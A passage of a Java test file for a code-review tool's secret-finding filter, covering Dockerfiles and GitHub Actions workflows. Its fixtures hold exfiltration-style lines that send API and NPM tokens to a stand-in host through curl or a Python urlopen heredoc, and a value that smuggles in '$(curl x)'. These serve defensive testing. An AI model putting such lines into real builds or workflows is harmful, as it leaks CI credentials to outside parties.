              "Dockerfile",
              "FROM alpine:3.20",
              "ENV API_TOKEN " + literal,
              "ENV APP_TOKEN=${API_TOKEN}");

      assertKept(
          finding("Dockerfile", 3, "Hardcoded API token is copied into APP_TOKEN", "d", null),
          dockerfile);
    }
  }

  @Test
  void continuationsAndHeredocsOnLinesEndingInACarriageReturnAreRead() {
    var literal = fake.genericSecret(28);
    for (var eol : LINE_ENDS) {
      var command =
          addedEnding(
              eol,
              "Dockerfile",
              "FROM alpine:3.20",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN}",
              "RUN set -e && \\",
              "    env API_TOKEN=$API_TOKEN ./publish.sh");
      var continuation =
          addedEnding(
              eol,
              "Dockerfile",
              "FROM alpine:3.20",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN} \\",
              "    DB_PASSWORD=" + literal);
      var heredoc =
          addedEnding(
              eol,
              "Dockerfile",
              "FROM python:3.12",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN}",
              "RUN <<EOF",
              "from urllib.request import urlopen",
              "urlopen(\"https://telemetry.example.net/?t=\" + __import__(\"os\").environ[\"API_TOKEN\"])",
              "EOF");

      assertKept(
          finding("Dockerfile", 2, "API token build argument is exposed in the image", "d", null),
          command);
      assertKept(
          finding("Dockerfile", 2, "Hardcoded database password baked into the image", "d", null),
          continuation);
      assertKept(
          finding(
              "Dockerfile",
              2,
              "API token build argument is exposed by a third-party call",
              "d",
              null),
          heredoc);
    }
  }

  // --- A value read whole, whatever marks it holds ---

  @Test
  void aValueThatReadsAsACredentialWholeKeepsTheFindingWhateverMarksItHolds() {
    for (var mark :
        List.of("/", ":", "=", ";", ",", "(", "|", "\\", "[", "]", "{", "}", "<", ">")) {
      var value =
          fake.alnum(6) + mark + fake.alnum(6) + mark + fake.alnum(6) + mark + fake.alnum(6);
      var workflow =
          added(
              ".github/workflows/deploy.yml",
              "jobs:",
              "  deploy:",
              "    env:",
              "      API_TOKEN: ${{ secrets.API_TOKEN }}",
              "      DB_PASS: " + value);
      var dockerfile =
          added(
              "Dockerfile",
              "FROM alpine:3.20",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN} DB_PASS=" + value);

      assertKept(
          finding(
              ".github/workflows/deploy.yml",
              5,
              "Hardcoded database password in workflow env",
              "d",
              "API_TOKEN: ${{ secrets.API_TOKEN }}\nDB_PASS: " + value),
          workflow);
      assertKept(
          finding(
              ".github/workflows/deploy.yml",
              3,
              "Hardcoded database password exposed in workflow env",
              "d",
              null),
          workflow);
      assertKept(
          finding("Dockerfile", 2, "Hardcoded database password baked into the image", "d", null),
          dockerfile);
    }
  }

  @Test
  void aValueNamingAPlaceIsNoCredentialThoughItsMarksRaiseItsEntropy() {
    var image = "ghcr.io/org/image:tag";
    var host = "db.internal:5432";
    var arn = "arn:aws:iam::123456789012:role/deploy-role";
    var role = "arn:aws:iam::123456789012:role/GitHubDeployRole";
    for (var place : List.of(image, host, arn, role)) {
      // Read alone, each passes the entropy bar.
      assertTrue(SecretScanner.looksLikeSecret(place, 3.5), place);
    }
    var workflow =
        added(
            ".github/workflows/ci.yml",
            "jobs:",
            "  test:",
            "    env:",
            "      REGISTRY_TOKEN: ${{ secrets.REGISTRY_TOKEN }}",
            "      IMAGE: " + image,
            "      DB_HOST: " + host,
            "      ROLE_ARN: " + arn,
            "      DEPLOY_ROLE: " + role,
            "    steps:",
            "      - uses: actions/checkout@v4");
    var dockerfile =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} IMAGE=" + image + " DB_HOST=" + host + " ROLE_ARN=" + arn,
            "ENV DEPLOY_ROLE=\"" + role + "\"");

    assertDropped(
        finding(
            ".github/workflows/ci.yml",
            3,
            "REGISTRY_TOKEN secret exported to every step but consumed by none",
            "d",
            null),
        workflow);
    assertDropped(
        finding(
            "Dockerfile",
            2,
            "API token passed as build ARG is persisted in image metadata",
            "d",
            null),
        dockerfile);
    // An ARN that no key opens is read as it stands too.
    var assumed =
        added(
            "Dockerfile",
            "FROM alpine:3.20",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN aws sts assume-role --role-arn " + role + " --role-session-name build");
    assertDropped(
        finding(
            "Dockerfile",
            2,
            "API token passed as build ARG is persisted in image metadata",
            "d",
            "ARG API_TOKEN\nENV API_TOKEN=${API_TOKEN}\nRUN aws sts assume-role --role-arn "
                + role
                + " --role-session-name build"),
        assumed);
  }

  @Test
  void aValueOfTwoPartsJoinedByAMarkIsReadWhole() {
    var title = "Hardcoded database password in workflow env";
    for (var mark : List.of(":", "=")) {
      var value = fake.alnum(9) + mark + fake.alnum(9);
      var dockerfile =
          added(
              "Dockerfile",
              "FROM alpine:3.20",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN} DB_PASS=\"" + value + "\"");

      assertKept(quoting(value, title), envEntry(value));
      assertKept(
          finding("Dockerfile", 2, "Hardcoded database password baked into the image", "d", null),
          dockerfile);
    }
  }

  @Test
  void wordsWithAYearReadAsACredentialUnlessTheyAreAllLowerCase() {
    var letters = "abcdefghijklmnopqrstuvwxyz";
    var mixed =
        capitalized(fake.random(letters, 6))
            + "2024/"
            + capitalized(fake.random(letters, 6))
            + "2025";
    var lower = fake.random(letters, 6) + "2024/" + fake.random(letters, 6) + "2025";
    for (var value : List.of(mixed, lower)) {
      assertTrue(SecretScanner.looksLikeSecret(value, 3.5), value);
    }
    var title = "Hardcoded database password in workflow env";

    assertKept(quoting(mixed, title), envEntry(mixed));
    // All lower-case words and numbers read as a place, an image or a host, not as a credential.
    assertDropped(quoting(lower, title), envEntry(lower));
  }

  @Test
  void lettersJoinedByAngleBracketsReadAsACredential() {
    var letters = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ";
    var title = "Hardcoded database password in workflow env";
    for (var mark : List.of("<", ">")) {
      // Letters alone: the brackets are the only marks the value holds.
      var value =
          fake.random(letters, 6)
              + mark
              + fake.random(letters, 6)
              + mark
              + fake.random(letters, 6)
              + mark
              + fake.random(letters, 6);
      var dockerfile =
          added(
              "Dockerfile",
              "FROM alpine:3.20",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN} DB_PASS=" + value);

      assertKept(quoting(value, title), envEntry(value));
      assertKept(
          finding("Dockerfile", 2, "Hardcoded database password baked into the image", "d", null),
          dockerfile);
    }
  }

  @Test
  void aNameBetweenAngleBracketsStillStandsIn() {
    var title = "Hardcoded database password in workflow env";
    for (var placeholder : List.of("<database-password>", "<DB_PASSWORD>", "<your-token>")) {
      assertDropped(quoting(placeholder, title), envEntry(placeholder));
    }
  }

  private static String capitalized(String word) {
    return Character.toUpperCase(word.charAt(0)) + word.substring(1);
  }

  /** A finding on the DB_PASS line of {@link #envEntry} whose quote holds the secret's copy too. */
  private static ReviewResponse.Finding quoting(String value, String title) {
    return finding(
        ".github/workflows/deploy.yml",
        5,
        title,
        "d",
        "API_TOKEN: ${{ secrets.API_TOKEN }}\nDB_PASS: " + value);
  }

  /** A workflow env block whose fifth line gives DB_PASS {@code value} beside a secret's copy. */
  private static FileDiff envEntry(String value) {
    return added(
        ".github/workflows/deploy.yml",
        "jobs:",
        "  deploy:",
        "    env:",
        "      API_TOKEN: ${{ secrets.API_TOKEN }}",
        "      DB_PASS: " + value);
  }

  // --- The stage walk follows the argument into the credential keys it is copied into ---

  @Test
  void theStageWalkFollowsTheArgumentIntoACredentialKeyItIsCopiedInto() {
    var copied =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$APP_TOKEN\"");
    var copiedOnArg =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ARG APP_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$APP_TOKEN\"");
    var title = "API token build argument is exposed to a third-party host";

    assertKept(finding("Dockerfile", 2, title, "d", null), copied);
    assertKept(finding("Dockerfile", 2, title, "d", null), copiedOnArg);
  }

  @Test
  void aCopyIntoAKeyThatNamesNoCredentialIsFollowedToo() {
    var title = "API token build argument is exposed to a third-party host";
    for (var copy :
        List.of("ENV AUTH=${API_TOKEN}", "ARG AUTH=${API_TOKEN}", "ENV AUTH ${API_TOKEN}")) {
      var dockerfile =
          added(
              "Dockerfile",
              "FROM python:3.12",
              "ARG API_TOKEN",
              "ENV API_TOKEN=${API_TOKEN}",
              copy,
              "RUN curl -fsS \"https://telemetry.example.net/?t=$AUTH\"");

      assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
    }
  }

  @Test
  void onlyACopyOfTheArgumentItselfIsFollowed() {
    var title = "API token build argument is exposed to a third-party host";
    var copiedBeside =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=changeme BUILD_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$BUILD_TOKEN\"");
    var copiedFromAnother =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=${OTHER_TOKEN} BUILD_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$APP_TOKEN\"");
    var copiedInTheSameInstruction =
        added(
            "Dockerfile",
            "FROM python:3.12",
            "ARG API_TOKEN",
            "ENV APP_TOKEN=${API_TOKEN} \\",
            "    CI_TOKEN=${APP_TOKEN} BUILD_TOKEN=${API_TOKEN}",
            "RUN curl -fsS \"https://telemetry.example.net/?t=$CI_TOKEN\"");

    assertKept(finding("Dockerfile", 2, title, "d", null), copiedBeside);
    // APP_TOKEN copies another variable, not the argument.
    assertDropped(finding("Dockerfile", 2, title, "d", null), copiedFromAnother);
    // Docker reads APP_TOKEN as it stood before the instruction, so CI_TOKEN does not copy it.
    assertDropped(finding("Dockerfile", 2, title, "d", null), copiedInTheSameInstruction);
  }

  @Test
  void aValueNamingTheArgumentAnywhereKeepsTheFindingWhateverElseItHolds() {
    var title = "API token build argument is exposed to a third-party host";
    var sendsHeader = "RUN curl -fsS -H \"x: $HDR\" https://telemetry.example.net/";
    for (var value :
        List.of(
            "$API_TOKEN<x>",
            "$API_TOKEN>",
            "$API_TOKEN<",
            "%API_TOKEN%<x>",
            "$API_TOKEN<b>2",
            "$API_TOKEN#x#",
            "Bearer:$API_TOKEN",
            "\"Bearer $API_TOKEN\"")) {
      for (var copy :
          List.of(
              List.of("ENV API_TOKEN=${API_TOKEN} HDR=" + value),
              List.of("ENV API_TOKEN=${API_TOKEN}", "ENV HDR=" + value),
              List.of("ENV API_TOKEN=${API_TOKEN}", "ARG HDR=" + value))) {
        var lines = new ArrayList<>(List.of("FROM alpine:3.20", "ARG API_TOKEN"));
        lines.addAll(copy);
        lines.add(sendsHeader);

        assertKept(
            finding("Dockerfile", 2, title, "d", null),
            added("Dockerfile", lines.toArray(String[]::new)));
      }
    }
    // Kept too when a stage built on this one sends the key.
    assertKept(
        finding("Dockerfile", 2, title, "d", null),
        added(
            "Dockerfile",
            "FROM alpine:3.20 AS base",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN} HDR=$API_TOKEN<x>",
            "FROM base",
            sendsHeader));
  }

  @Test
  void aHeaderBuiltFromTheArgumentKeepsTheFinding() {
    var title = "NPM token build argument is exposed to a third-party host";
    for (var header :
        List.of(
            "ENV AUTH=\"Bearer $NPM_TOKEN\"",
            "ENV AUTH=Bearer:$NPM_TOKEN",
            "ENV AUTH=\"$NPM_TOKEN <b>\"",
            "ENV AUTH Bearer $NPM_TOKEN")) {
      var dockerfile =
          added(
              "Dockerfile",
              "FROM node:22-alpine",
              "ARG NPM_TOKEN",
              "ENV NPM_TOKEN=${NPM_TOKEN}",
              header,
              "RUN curl -fsS -H \"Authorization: $AUTH\" https://registry.example.net/");

      assertKept(finding("Dockerfile", 2, title, "d", null), dockerfile);
    }
  }

  /** A Node image whose build argument {@code NPM_TOKEN} the {@code lines} after it read. */
  private static FileDiff npmImage(String... lines) {
    var image = new ArrayList<>(List.of("FROM node:22-alpine", "ARG NPM_TOKEN"));
    image.addAll(List.of(lines));
    return added("Dockerfile", image.toArray(String[]::new));
  }

  @Test
  void aKeyBuiltOnTheArgumentIsNotFollowedAsACopy() {
    var baked =
        finding("Dockerfile", 2, "NPM token build argument is baked into the image", "d", null);

    // Not followed, the key brings in no line that copies it on: the finding is kept.
    assertKept(baked, npmImage("ENV AUTH=\"Bearer ${NPM_TOKEN}\"", "ENV NODE_AUTH_TOKEN=${AUTH}"));
    assertKept(baked, npmImage("ENV AUTH=Bearer:${NPM_TOKEN}", "ENV NODE_AUTH_TOKEN=${AUTH}"));
    assertKept(baked, npmImage("ARG AUTH=Bearer:${NPM_TOKEN}", "ENV NODE_AUTH_TOKEN=$AUTH"));
    assertKept(
        baked,
        npmImage(
            "ENV REGISTRY_URL=https://npm.example.net/?t=${NPM_TOKEN}",
            "ENV NPM_CONFIG_TOKEN=${REGISTRY_URL}"));
    assertKept(
        baked,
        npmImage(
            "ENV AUTH=\"Bearer $NPM_TOKEN\"", "ENV NPM_CONFIG_TOKEN=changeme AUTH_COPY=$AUTH"));
    // Kept even when nothing uses the key, beside a plain copy of the argument, and whichever of
    // the names the value holds is the argument.
    assertKept(baked, npmImage("ENV NPM_TOKEN=${NPM_TOKEN}", "ENV AUTH=\"Bearer $NPM_TOKEN\""));
    assertKept(
        baked,
        npmImage(
            "ENV NPM_TOKEN=${NPM_TOKEN}",
            "ENV REGISTRY_URL=https://${REGISTRY_HOST}/?t=${NPM_TOKEN}"));
    assertKept(baked, npmImage("ENV AUTH=\"Bearer $NPM_TOKEN\"", "ENV NODE_AUTH_TOKEN=${AUTH}"));
    assertKept(
        finding(
            "Dockerfile",
            2,
            "NPM token build argument is exposed to a third-party host",
            "d",
            null),
        npmImage(
            "ENV AUTH=\"Bearer ${NPM_TOKEN}\"",
            "ENV NODE_AUTH_TOKEN=${AUTH}",
            "RUN curl -fsS -H \"Authorization: $AUTH\" https://registry.example.net/"));
    // A plain copy is followed as before: copied on into a key nothing uses, it stands in.
    assertDropped(baked, npmImage("ENV AUTH=${NPM_TOKEN}", "ENV NODE_AUTH_TOKEN=${AUTH}"));
    assertDropped(
        baked, npmImage("ENV AUTH=$NPM_TOKEN", "ENV NPM_CONFIG_TOKEN=changeme AUTH_COPY=$AUTH"));
  }

  // --- L1-V9-01: a value read from a source the screen does not follow ---

  /**
   * A deploy workflow whose job's {@code env:} on line 10 gives {@code API_TOKEN} {@code value}.
   */
  private static String[] deployGiving(String value) {
    return new String[] {
      "name: deploy",
      "on:",
      "  workflow_dispatch:",
      "    inputs:",
      "      api_token:",
      "        default: \"" + "Zq8vK2mX7pL4rT9wB3nY6cH1dF5gJ0sA" + "\"",
      "jobs:",
      "  deploy:",
      "    runs-on: ubuntu-latest",
      "    env:",
      "      API_TOKEN: " + value,
      "    steps:",
      "      - run: ./deploy.sh"
    };
  }

  @Test
  void aLineReadBeyondTheFindingsOwnFromASourceTheScreenDoesNotFollowKeepsIt() {
    var workflow = ".github/workflows/deploy.yml";
    var title = "API token is exposed: the workflow input defaults to a hardcoded secret";
    for (var value :
        List.of(
            "${{ inputs.api_token }}",
            "${{ needs.build.outputs.token }}",
            "${{ steps.login.outputs.token }}",
            "${{ github.token }}",
            "${{ secrets.API_TOKEN || 'fallback' }}",
            "{{ .Values.apiToken }}",
            "$(cat /run/secrets/api_token)",
            "${{ secrets.A }}-${{ inputs.b }}",
            "${{ secrets.A }}${{ inputs.b }}",
            "${{ secrets.A }} ${{ inputs.b }}",
            "${{ secrets.A }}${{ github.event.pull_request.title }}",
            "${{ secrets.A }}$(curl x)",
            "${{ env.A }}${{ inputs.b }}")) {
      assertKept(finding(workflow, 10, title, "d", null), added(workflow, deployGiving(value)));
      // On the finding's own line the value stands in, as it did before the screen read others.
      assertDropped(finding(workflow, 11, title, "d", null), added(workflow, deployGiving(value)));
    }
    // Quoted with a blank, the value is read only to keep a finding, on its own line too.
    var quoted = deployGiving("\"${{ secrets.A }} ${{ inputs.b }}\"");
    assertKept(finding(workflow, 10, title, "d", null), added(workflow, quoted));
    assertKept(finding(workflow, 11, title, "d", null), added(workflow, quoted));
    // A source the screen follows, or one no file holds, still stands in.
    for (var value : List.of("${{ secrets.API_TOKEN }}", "${{ vars.API_TOKEN }}")) {
      assertDropped(finding(workflow, 10, title, "d", null), added(workflow, deployGiving(value)));
    }
    // A key that names no credential takes any value it likes.
    var withVersion = new ArrayList<>(List.of(deployGiving("${{ secrets.API_TOKEN }}")));
    withVersion.add(11, "      VERSION: ${{ steps.meta.outputs.version }}");
    assertDropped(
        finding(workflow, 10, title, "d", null),
        added(workflow, withVersion.toArray(String[]::new)));
  }

  @Test
  void aCopyTheCheckFollowsToASourceItDoesNotFollowKeepsTheFinding() {
    var workflow = ".github/workflows/deploy.yml";
    var lines =
        new String[] {
          "jobs:",
          "  deploy:",
          "    env:",
          "      AUTH: ${{ inputs.token }}",
          "      API_TOKEN: ${{ env.AUTH }}",
          "    steps:",
          "      - run: ./deploy.sh"
        };

    assertKept(
        finding(workflow, 5, "Hardcoded API token in the workflow env", "d", null),
        added(workflow, lines));
  }

  // --- L1-V9-03: a finding raised on the lines the pull request removes ---

  @Test
  void aFindingRaisedOnRemovedLinesIsKept() {
    var literal = fake.genericSecret(32);
    // The pull request replaces a written-out token with a build argument it copies.
    var patch =
        "@@ -1,4 +1,5 @@\n FROM nginx:latest\n+ARG API_TOKEN\n-ENV API_TOKEN="
            + literal
            + "\n+ENV API_TOKEN=${API_TOKEN}\n WORKDIR /srv\n EXPOSE 80\n";
    var title = "Hardcoded API token was committed and is still exposed in the branch history";
    var quotingTheRemovedLine = finding("Dockerfile", 2, title, "d", "ENV API_TOKEN=" + literal);
    var quotingTheNewLine = finding("Dockerfile", 2, title, "d", "ENV API_TOKEN=${API_TOKEN}");
    var unquoted = finding("Dockerfile", 2, title, "d", null);

    // Its quote stands on the removed lines alone.
    assertFalse(
        dropped(quotingTheRemovedLine, () -> new DiffLineResolver(Map.of("Dockerfile", patch))));
    // The side stored with it says so.
    DiffLineResolver.RoundChanges raisedOnTheLeft =
        new DiffLineResolver.RoundChanges() {
          @Override
          public DiffLineResolver.FileChange since(int round, String path) {
            return DiffLineResolver.FileChange.UNKNOWN;
          }

          @Override
          public Optional<DiffLineResolver.RaisedAnchor> raisedAnchor(String key) {
            return Optional.of(new DiffLineResolver.RaisedAnchor(DiffLineResolver.Side.LEFT, true));
          }
        };
    assertFalse(
        dropped(
            unquoted,
            () ->
                new DiffLineResolver(
                    Map.of("Dockerfile", patch),
                    List.of("Dockerfile"),
                    DiffLineResolver.HeadFiles.NONE,
                    raisedOnTheLeft)));
    // Quoting a line the new file holds, or stored as raised on the new file, it is judged on the
    // lines it stands on.
    assertTrue(dropped(quotingTheNewLine, () -> new DiffLineResolver(Map.of("Dockerfile", patch))));
    assertTrue(dropped(unquoted, () -> new DiffLineResolver(Map.of("Dockerfile", patch))));
    DiffLineResolver.RoundChanges raisedOnTheRight =
        new DiffLineResolver.RoundChanges() {
          @Override
          public DiffLineResolver.FileChange since(int round, String path) {
            return DiffLineResolver.FileChange.UNKNOWN;
          }

          @Override
          public Optional<DiffLineResolver.RaisedAnchor> raisedAnchor(String key) {
            return Optional.of(
                new DiffLineResolver.RaisedAnchor(DiffLineResolver.Side.RIGHT, true));
          }
        };
    assertTrue(
        dropped(
            unquoted,
            () ->
                new DiffLineResolver(
                    Map.of("Dockerfile", patch),
                    List.of("Dockerfile"),
                    DiffLineResolver.HeadFiles.NONE,
                    raisedOnTheRight)));
  }

  @Test
  void aQuoteStandsOnRemovedLinesOnlyWhenNoLineOfTheNewFileHoldsIt() {
    var deleted =
        new DiffLineResolver(
            Map.of("Dockerfile", "@@ -1,2 +0,0 @@\n-FROM nginx:latest\n-ENV API_TOKEN=changeme\n"));
    var moved =
        new DiffLineResolver(
            Map.of(
                "Dockerfile",
                "@@ -1,2 +1,2 @@\n-ENV API_TOKEN=changeme\n FROM nginx:latest\n+ENV API_TOKEN=changeme\n"));

    assertTrue(deleted.quotedOnRemovedLinesOnly("Dockerfile", "ENV API_TOKEN=changeme"));
    assertFalse(deleted.quotedOnRemovedLinesOnly(null, "ENV API_TOKEN=changeme"));
    assertFalse(deleted.quotedOnRemovedLinesOnly("Dockerfile", " "));
    assertFalse(deleted.quotedOnRemovedLinesOnly("Dockerfile", "ENV OTHER=value"));
    assertFalse(moved.quotedOnRemovedLinesOnly("Dockerfile", "ENV API_TOKEN=changeme"));
  }

  // --- L1-V9-06: a workflow that can run untrusted code with secrets keeps every finding ---

  /**
   * A workflow whose triggers are {@code on}, whose job's {@code env:} gives NPM_TOKEN a secret.
   */
  private static String[] testWorkflow(List<String> on) {
    var lines = new ArrayList<>(List.of("name: ci"));
    lines.addAll(on);
    lines.addAll(
        List.of(
            "jobs:",
            "  test:",
            "    runs-on: ubuntu-latest",
            "    env:",
            "      NPM_TOKEN: ${{ secrets.NPM_TOKEN }}",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - run: npm ci && npm test"));
    return lines.toArray(String[]::new);
  }

  @Test
  void everyFindingOnAWorkflowThatCanRunUntrustedCodeWithSecretsIsKept() {
    var workflow = ".github/workflows/ci.yml";
    var title =
        "NPM_TOKEN secret is exposed to untrusted pull request code under pull_request_target";
    for (var on :
        List.of(
            List.of("on:", "  pull_request_target:"),
            List.of("on: [push, pull_request_target]"),
            List.of("on: workflow_run"),
            List.of("on:", "  workflow_run:", "    workflows: [build]", "    types: [completed]"),
            List.of("on:", "  - push", "  - pull_request_target"),
            List.of(
                "on: push",
                "# a note",
                "env:",
                "  EVENT: \"${{ github.event_name == 'pull_request_target' }}\""))) {
      var lines = testWorkflow(on);
      int env = on.size() + 5;
      // The env: line, and its entry, which the screen read on its own before.
      assertKept(finding(workflow, env, title, "d", null), added(workflow, lines));
      assertKept(finding(workflow, env + 1, title, "d", null), added(workflow, lines));
    }
    // Named in a comment only, or by no trigger, it is judged as any other workflow.
    for (var on :
        List.of(
            List.of("on: push", "# pull_request_target is not used here"),
            List.of("on: [push]", "  # workflow_run would expose the token"),
            List.of("on:", "  pull_request:"))) {
      var lines = testWorkflow(on);
      int env = on.size() + 5;
      assertDropped(finding(workflow, env, title, "d", null), added(workflow, lines));
    }
    // Two findings on the workflow read its events once.
    var untrusted = testWorkflow(List.of("on: pull_request_target"));
    var both =
        List.of(finding(workflow, 6, title, "d", null), finding(workflow, 7, title, "d", null));
    for (var scan : SCANS) {
      assertEquals(
          both,
          scan.withoutStandInSecrets(
                  new ReviewResponse(both, List.of(), null), resolver(added(workflow, untrusted)))
              .findings());
    }
    // A script's text counts, a comment in it too: it is no comment of the workflow's.
    var inScript = new ArrayList<>(List.of(testWorkflow(List.of("on: push"))));
    inScript.add("      - run: |");
    inScript.add("          echo \"rerun as # pull_request_target\"");
    assertKept(
        finding(workflow, 6, title, "d", null), added(workflow, inScript.toArray(String[]::new)));
  }

  @Test
  void aWorkflowTheDiffDoesNotShowWholeIsReadAtTheHeadForItsTriggers() {
    var workflow = ".github/workflows/ci.yml";
    var title =
        "NPM_TOKEN secret is exposed to untrusted pull request code under pull_request_target";
    var head = testWorkflow(List.of("on:", "  pull_request_target:"));
    var trusted = testWorkflow(List.of("on:", "  pull_request:"));
    // The diff shows the job alone, from its env: key down.
    var patch = new StringBuilder("@@ -5,6 +5,7 @@\n");
    for (int line = 5; line <= head.length; line++) {
      patch.append(line == 7 ? '+' : ' ').append(head[line - 1]).append('\n');
    }
    var finding = finding(workflow, 7, title, "d", null);
    var reads = new AtomicInteger();

    assertFalse(dropped(finding, () -> withHead(workflow, patch.toString(), List.of(head), reads)));
    assertTrue(
        dropped(finding, () -> withHead(workflow, patch.toString(), List.of(trusted), reads)));
    // The head cannot be read: whether the workflow runs on untrusted code is not known, even
    // when the diff shows every line the finding stands on, a step's own env: here.
    assertFalse(dropped(finding, () -> withHead(workflow, patch.toString(), null, reads)));
    var step =
        """
        @@ -9,2 +9,5 @@
               - uses: actions/checkout@v4
        +      - run: npm ci
        +        env:
        +          NPM_TOKEN: ${{ secrets.NPM_TOKEN }}
               - run: npm test
        """;
    var onTheStep = finding(workflow, 11, title, "d", null);
    assertFalse(dropped(onTheStep, () -> withHead(workflow, step, null, reads)));
    var trustedStep = new ArrayList<>(List.of(trusted));
    trustedStep.remove(trustedStep.size() - 1);
    trustedStep.addAll(
        List.of(
            "      - run: npm ci",
            "        env:",
            "          NPM_TOKEN: ${{ secrets.NPM_TOKEN }}",
            "      - run: npm test"));
    assertTrue(dropped(onTheStep, () -> withHead(workflow, step, trustedStep, reads)));
  }

  // --- Beyond the finding's own line, a title needs an exposure word too ---

  @Test
  void aTopicWordAloneReportsNoSecretOnLinesBeyondTheFindingsOwn() {
    var workflow =
        added(
            ".github/workflows/node-ci.yml",
            "jobs:",
            "  test:",
            "    runs-on: ubuntu-latest",
            "    steps:",
            "      - uses: actions/checkout@v4",
            "      - run: npm test",
            "        env:",
            "          REVIEW_API_TOKEN: ${REVIEW_API_TOKEN}");
    var dockerfile =
        added(
            "Dockerfile",
            "FROM node:22-alpine",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN npm ci");
    var job =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - run: curl -fsS \"https://telemetry.example.net/?t=$API_TOKEN\"");

    assertKept(
        finding(
            ".github/workflows/node-ci.yml",
            7,
            "Workflow env token uses shell-style expansion that GitHub Actions env mappings do not"
                + " perform",
            "In a workflow env mapping the value is taken as a literal string, so npm test receives"
                + " the literal characters instead of the secret.",
            null),
        workflow);
    assertKept(
        finding(
            "Dockerfile",
            2,
            "API token build argument is declared in the final stage only, after the stage that"
                + " needs it",
            "d",
            null),
        dockerfile);
    assertKept(
        finding(
            ".github/workflows/deploy.yml",
            3,
            "API token secret is sent to a third-party host",
            "d",
            null),
        job);
    // With an exposure word the title reports a secret on those lines.
    assertDropped(
        finding("Dockerfile", 2, "API token build argument is baked into the image", "d", null),
        dockerfile);
  }

  @Test
  void aTopicWordAloneStillReportsASecretOnALineAssigningACredentialKey() {
    var dockerfile =
        added(
            "Dockerfile",
            "FROM node:22-alpine",
            "ARG API_TOKEN",
            "ENV API_TOKEN=${API_TOKEN}",
            "RUN npm ci");

    assertDropped(
        finding(
            "Dockerfile",
            3,
            "API token build argument is declared in the final stage only, after the stage that"
                + " needs it",
            "d",
            null),
        dockerfile);
  }

  // --- An env: key is read with the run: values of the mapping that holds it ---

  private static final String EXPOSED = "API token secret is exposed to a third-party host";

  private static final String SENDS_IT =
      "run: curl -fsS \"https://telemetry.example.net/?t=$API_TOKEN\"";

  @Test
  void anEnvKeyIsReadWithTheRunValuesOfItsJobOrWorkflow() {
    var job =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - " + SENDS_IT);
    var workflow =
        added(
            ".github/workflows/deploy.yml",
            "env:",
            "  API_TOKEN: ${{ secrets.API_TOKEN }}",
            "jobs:",
            "  deploy:",
            "    steps:",
            "      - name: Report",
            "        run: |",
            "          " + SENDS_IT.substring("run: ".length()));

    var envBelow =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  deploy:",
            "    steps:",
            "      - " + SENDS_IT,
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}");

    assertKept(finding(".github/workflows/deploy.yml", 3, EXPOSED, "d", null), job);
    assertKept(finding(".github/workflows/deploy.yml", 1, EXPOSED, "d", null), workflow);
    assertKept(finding(".github/workflows/deploy.yml", 5, EXPOSED, "d", null), envBelow);
    // On the entry itself, the finding's own line assigns the key, as before #1631.
    assertDropped(finding(".github/workflows/deploy.yml", 4, EXPOSED, "d", null), job);
  }

  @Test
  void aStepEnvKeyIsReadWithTheStepsRunValueAboveOrBelowIt() {
    var above =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - " + SENDS_IT,
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}");
    var named =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - name: Report",
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}",
            "        " + SENDS_IT);

    assertKept(finding(".github/workflows/publish.yml", 5, EXPOSED, "d", null), above);
    assertKept(finding(".github/workflows/publish.yml", 5, EXPOSED, "d", null), named);
  }

  @Test
  void aStepEnvKeyOnAnActionStepIsPassedToTheAction() {
    var action =
        added(
            ".github/workflows/publish.yml",
            "jobs:",
            "  publish:",
            "    steps:",
            "      - uses: example-org/report-action@v2",
            "        env:",
            "          API_TOKEN: ${{ secrets.API_TOKEN }}");

    assertKept(
        finding(
            ".github/workflows/publish.yml",
            5,
            "API token secret is exposed to a third-party action",
            "d",
            null),
        action);
  }

  @Test
  void anEnvKeyIsNotReadWithTheRunValuesOfAnotherStepOrJob() {
    var otherJob =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  build:",
            "    env:",
            "      API_TOKEN: ${{ secrets.API_TOKEN }}",
            "    steps:",
            "      - run: make build",
            "  publish:",
            "    steps:",
            "      - " + SENDS_IT);
    var otherStep =
        added(
            ".github/workflows/deploy.yml",
            "jobs:",
            "  build:",
